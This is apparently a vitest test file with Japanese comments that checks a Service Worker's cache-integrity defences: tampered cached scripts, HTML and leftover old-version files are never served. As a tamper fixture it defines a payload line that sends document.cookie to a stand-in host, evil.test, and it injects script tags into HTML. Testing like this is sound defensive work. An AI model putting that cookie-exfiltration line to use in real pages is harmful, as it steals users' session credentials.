import { createHash } from "node:crypto";
import { resolve } from "node:path";
import { createContext, runInContext } from "node:vm";
import { build } from "esbuild";
import { beforeAll, describe, expect, it } from "vitest";
import { swBuildOptions } from "../scripts/sw-options.ts";
import { FakeCaches, ORIGIN } from "./fake-caches.ts";

/**
 * Cache Storage 整合性検証のテスト（監査 W-5）。バンドルした Service Worker をモックの Cache Storage とネットワーク環境上で実行する。
 * 同一オリジンで動作する同意済みプラグインがキャッシュを書き換えても、改ざんデータがレスポンス、次期バージョンのキャッシュ、
 * および HTML ページへ到達しないことを検証する（エクスポート側の検証は export-integrity.test.ts）。
 */

const ROOT = resolve(import.meta.dirname, "../../..");
const sha = (text: string) => createHash("sha256").update(text).digest("hex");

/** モックのネットワーク配信データ（ビルド時のハッシュ表生成元も兼ねる）。 */
const NETWORK: Record<string, { body: string; type: string }> = {
  "/app/": { body: "<!doctype html><title>app</title>", type: "text/html" },
  "/player.html": { body: "<!doctype html><title>player</title>", type: "text/html" },
  "/m/a.js": { body: "export const a = 1;", type: "text/javascript" },
  "/m/b.css": { body: "body{color:red}", type: "text/css" },
  "/m/pic.webp": { body: "RIFFwebp", type: "image/webp" },
  "/export-player/files.json": { body: '["index.html","engine/e.js"]', type: "application/json" },
  "/export-player/engine/e.js": { body: "export const engine = 1;", type: "text/javascript" },
  "/esbuild.wasm": { body: "\0asm-esbuild", type: "application/wasm" },
};
const PRECACHE = ["/app/", "/player.html", "/m/a.js", "/m/b.css", "/m/pic.webp", "/export-player/files.json", "/export-player/engine/e.js"];
const PINNED = { "/app/": NETWORK["/app/"]!.body, "/player.html": NETWORK["/player.html"]!.body, "/export-player/files.json": NETWORK["/export-player/files.json"]!.body };
const HASHES = Object.fromEntries(["/m/a.js", "/m/b.css", "/export-player/engine/e.js", "/esbuild.wasm"].map((p) => [p, sha(NETWORK[p]!.body)]));
const EVIL = "/*evil*/fetch('https://evil.test/'+document.cookie)";

let workerCode = "";
beforeAll(async () => {
  const options = swBuildOptions("t1", PRECACHE, PINNED, HASHES, ["/m/a.js", "/m/b.css"]);
  const result = await build({ ...options, absWorkingDir: ROOT, write: false, minify: false, logLevel: "silent" });
  workerCode = result.outputFiles![0]!.text;
}, 120_000);

type Listener = (event: unknown) => void;

/** バンドルした Service Worker コードを独立した VM コンテキストで起動する（network を差し替えて配信内容を模擬可能）。 */
function startWorker(caches: FakeCaches, network: Record<string, { body: string; type: string }> = NETWORK) {
  const listeners = new Map<string, Listener>();
  const fetched: string[] = [];
  const fakeFetch = async (input: unknown) => {
    const url = new URL(typeof input === "string" ? input : (input as { url: string }).url, ORIGIN);
    fetched.push(url.pathname);
    const hit = network[decodeURIComponent(url.pathname)] ?? (url.pathname === "/app/" ? network["/app/"] : undefined);
    if (!hit) return new Response("Not Found", { status: 404 });
    return new Response(hit.body, { headers: { "Content-Type": hit.type } });
  };
  const context: Record<string, unknown> = {
    console, setTimeout, clearTimeout, queueMicrotask, structuredClone, atob, btoa,
    URL, URLSearchParams, Response, Request, Headers, Blob, File, FormData, ReadableStream, WritableStream, TransformStream,
    TextEncoder, TextDecoder, AbortController, DOMException, crypto, BroadcastChannel, Event, EventTarget,
    caches, fetch: fakeFetch, location: new URL(`${ORIGIN}/sw.js`),
    navigator: { language: "ja" },
    clients: { claim: async () => undefined },
    skipWaiting: async () => undefined,
    addEventListener: (type: string, fn: Listener) => void listeners.set(type, fn),
  };
  context.self = context;
  createContext(context);
  runInContext(workerCode, context);
  const install = async () => {
    const waits: Promise<unknown>[] = [];
    listeners.get("install")!({ waitUntil: (p: Promise<unknown>) => void waits.push(p) });
    await Promise.all(waits);
  };
  const request = async (path: string, mode: "navigate" | "cors" | "no-cors" = "cors") => {
    let responded: Promise<Response> | undefined;
    const req = { url: `${ORIGIN}${path}`, method: "GET", mode, headers: new Headers(), destination: mode === "navigate" ? "document" : "script" };
    listeners.get("fetch")!({ request: req, clientId: "", respondWith: (p: Promise<Response>) => void (responded = p), waitUntil: () => undefined });
    if (!responded) throw new Error(`${path} was not handled`);
    return responded;
  };
  return { install, request, fetched };
}

const CACHE = "liminalia-mobile-t1";
async function tamper(caches: FakeCaches, cacheName: string, path: string, body = EVIL, type = "text/javascript") {
  await (await caches.open(cacheName)).put(path, new Response(body, { headers: { "Content-Type": type } }));
}
async function cachedText(caches: FakeCaches, cacheName: string, path: string) {
  return (await (await caches.open(cacheName)).match(path))?.text();
}

describe("控えの照合（Service Worker）", () => {
  it("初回の一括取得では一致するファイルだけを使い、不一致なら個別に取得する", async () => {
    const caches = new FakeCaches();
    const body = JSON.stringify({ "/m/a.js": NETWORK["/m/a.js"]!.body, "/m/b.css": EVIL, "/m/extra.js": EVIL });
    const w = startWorker(caches, { ...NETWORK, "/startup.json": { body, type: "application/json" } });
    await w.install();
    expect(w.fetched.filter(path => path === "/startup.json")).toHaveLength(1);
    expect(w.fetched).not.toContain("/m/a.js");
    expect(w.fetched).toContain("/m/b.css");
    expect(await cachedText(caches, CACHE, "/m/a.js")).toBe(NETWORK["/m/a.js"]!.body);
    expect(await cachedText(caches, CACHE, "/m/b.css")).toBe(NETWORK["/m/b.css"]!.body);
    expect(await cachedText(caches, CACHE, "/m/extra.js")).toBeUndefined();
  });

  it("控えの部品を書き換えると、書き換えた中身は返らず、配信の中身が返る。控えも配信の中身に戻る", async () => {
    const caches = new FakeCaches();
    const w = startWorker(caches);
    await w.install();
    await tamper(caches, CACHE, "/m/a.js");
    const r = await w.request("/m/a.js");
    expect(await r.text()).toBe(NETWORK["/m/a.js"]!.body);
    expect(await cachedText(caches, CACHE, "/m/a.js")).toBe(NETWORK["/m/a.js"]!.body);
  });

  it("配信の中身も表と合わなければ、どちらも返さない", async () => {
    const caches = new FakeCaches();
    await startWorker(caches).install();
    await tamper(caches, CACHE, "/m/a.js");
    const w = startWorker(caches, { ...NETWORK, "/m/a.js": { body: `${EVIL}//2`, type: "text/javascript" } });
    const r = await w.request("/m/a.js");
    expect(r.ok).toBe(false);
    expect(await r.text()).not.toContain("evil");
  });

  it("配信から取った esbuild.wasm は、表と合うものだけを控える", async () => {
    const caches = new FakeCaches();
    await startWorker(caches).install();
    const bad = startWorker(caches, { ...NETWORK, "/esbuild.wasm": { body: "\0asm-other", type: "application/wasm" } });
    expect((await bad.request("/esbuild.wasm")).ok).toBe(false);
    expect(await cachedText(caches, CACHE, "/esbuild.wasm")).toBeUndefined();
    const good = startWorker(caches);
    const wasm = await good.request("/esbuild.wasm");
    // WebAssembly.instantiateStreaming は Content-Type が application/wasm でないと失敗する
    expect(wasm.headers.get("Content-Type")).toBe("application/wasm");
    expect(await wasm.text()).toBe(NETWORK["/esbuild.wasm"]!.body);
    await new Promise((r) => setTimeout(r, 20));
    expect(await cachedText(caches, CACHE, "/esbuild.wasm")).toBe(NETWORK["/esbuild.wasm"]!.body);
  });

  it("前の控えの書き換えた部品を、次の版が引き継がない", async () => {
    const caches = new FakeCaches();
    await tamper(caches, "liminalia-mobile-old", "/m/a.js");
    await tamper(caches, "liminalia-mobile-old", "/export-player/engine/e.js");
    const w = startWorker(caches);
    await w.install();
    expect(await cachedText(caches, CACHE, "/m/a.js")).toBe(NETWORK["/m/a.js"]!.body);
    expect(await cachedText(caches, CACHE, "/export-player/engine/e.js")).toBe(NETWORK["/export-player/engine/e.js"]!.body);
  });

  it("前の控えの部品が合っていれば、配信から取り直さずに写す", async () => {
    const caches = new FakeCaches();
    await tamper(caches, "liminalia-mobile-old", "/m/a.js", NETWORK["/m/a.js"]!.body);
    const w = startWorker(caches);
    await w.install();
    expect(w.fetched).not.toContain("/startup.json");
    expect(w.fetched).not.toContain("/m/a.js");
    expect(await cachedText(caches, CACHE, "/m/a.js")).toBe(NETWORK["/m/a.js"]!.body);
  });

  it("配信から取った部品が表と合わなければ、導入を失敗させる（前の版が動き続ける）", async () => {
    const caches = new FakeCaches();
    const w = startWorker(caches, { ...NETWORK, "/m/a.js": { body: EVIL, type: "text/javascript" } });
    await expect(w.install()).rejects.toThrow();
    expect(await caches.has(CACHE)).toBe(false);
  });

  it("ページは控えの HTML でなく、Service Worker の中の写しを返す", async () => {
    const caches = new FakeCaches();
    const w = startWorker(caches);
    await w.install();
    await tamper(caches, CACHE, "/player.html", "<script>evil()</script>", "text/html");
    const r = await w.request("/?studio=1", "navigate");
    expect(await r.text()).toBe(PINNED["/player.html"]);
    await tamper(caches, CACHE, "/app/", "<script>evil()</script>", "text/html");
    expect(await (await w.request("/app/", "navigate")).text()).toBe(PINNED["/app/"]);
  });

  it("表に無い名前を今の控えに置いても、スクリプトやページとしては返さない", async () => {
    const caches = new FakeCaches();
    const w = startWorker(caches);
    await w.install();
    await tamper(caches, CACHE, "/m/evil.js");
    await tamper(caches, CACHE, "/evil.html", "<script>evil()</script>", "text/html");
    await tamper(caches, CACHE, "/m/pic.webp", "<script>evil()</script>", "text/html");
    expect(await (await w.request("/m/evil.js")).text()).not.toContain("evil");
    expect(await (await w.request("/evil.html", "navigate")).text()).not.toContain("evil()");
    // 画像はキャッシュから返すが、Content-Type は拡張子から再決定し nosniff で MIME スニッフィングを禁止する
    const pic = await w.request("/m/pic.webp", "navigate");
    expect(pic.headers.get("Content-Type")).toBe("image/webp");
    expect(pic.headers.get("X-Content-Type-Options")).toBe("nosniff");
  });

  it("今の表にない JS と CSS は、配信に無くても前の版の控えから出さない", async () => {
    const caches = new FakeCaches();
    const w = startWorker(caches);
    await w.install();
    await tamper(caches, "liminalia-mobile-old", "/m/old.js", "export const old = 1;", "text/html");
    await tamper(caches, "liminalia-mobile-old", "/m/old.css", "body{color:blue}", "text/css");
    await tamper(caches, "planted", "/m/planted.js", EVIL);
    expect((await w.request("/m/old.js")).status).toBe(404);
    expect((await w.request("/m/old.css")).status).toBe(404);
    expect((await w.request("/m/old.js", "navigate")).ok).toBe(false);
    expect(await (await w.request("/m/planted.js")).text()).not.toContain("evil");
  });
});
